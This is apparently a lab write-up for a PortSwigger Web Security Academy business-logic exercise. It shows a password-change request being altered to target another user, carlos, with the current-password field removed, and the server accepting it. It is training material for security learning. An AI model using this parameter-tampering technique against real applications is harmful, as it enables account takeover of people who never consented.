---
title: "Weak Isolation on a Dual-Use Endpoint | PortSwigger"
description: >-
  Weak Isolation on a Dual-Use Endpoint notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: lightbulb
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Weak Isolation on a Dual-Use Endpoint

### Weak Isolation on Dual-use Endpoint

{% embed URL="https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-weak-isolation-on-dual-use-endpoint" %}

**Description of lab**

This lab is based on an erroneous assumption regarding the level of user privileges, based only on the parameters sent by the client. /
By exploiting a logical flaw in account management functionality, it is possible to take control of arbitrary accounts, including the administrator account.

** Target:**/
Access the admin account and delete user **carlos**.

**Provided credentials:**

* User: `wiener`
* Password: `peter`

<figure><img src="../../.gitbook/assets/{E26372DD-5036-4018-B508-159C238169A4}.png" alt=""><figcaption></figcaption></figure>

**Observation of password change mechanism**

Once connected to the `wiener` account, a feature allows you to change the password. /
The request sent to the server is as follows:

```bash
csrf=3wgY9AYHzbOWg73KitML2AQkY0fef2kK
&username=wiener
&current-password=peter
&new-password-1=jordan
&new-password-2=jordan
```

The server uses the `username` parameter provided by the client to determine the account to be changed.

<figure><img src="../../.gitbook/assets/{0FB80FBF-2698-440E-A47F-98F3CF059ACE}.png" alt=""><figcaption></figcaption></figure>

**Operating logical fault**

By changing the query, it is possible to target another user.

<figure><img src="../../.gitbook/assets/{08AB3451-19B9-46E0-A53C-968957C2C9D4}.png" alt=""><figcaption></figcaption></figure>

In addition, the `current-password` parameter is not properly checked.

Amended user request **carlos**:

{% code overflow="wrap" %}
```bash
csrf=3wgY9AYHzbOWg73KitML2AQkY0fef2kK
&username=carlos
&new-password-1=jordan
&new-password-2=jordan
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{4E75EAA8-6213-4018-A8B0-ECCB0BBA45BA}.png" alt=""><figcaption></figcaption></figure>

The server accepts the request and changes the password of the account **carlos**, without requiring the old password.
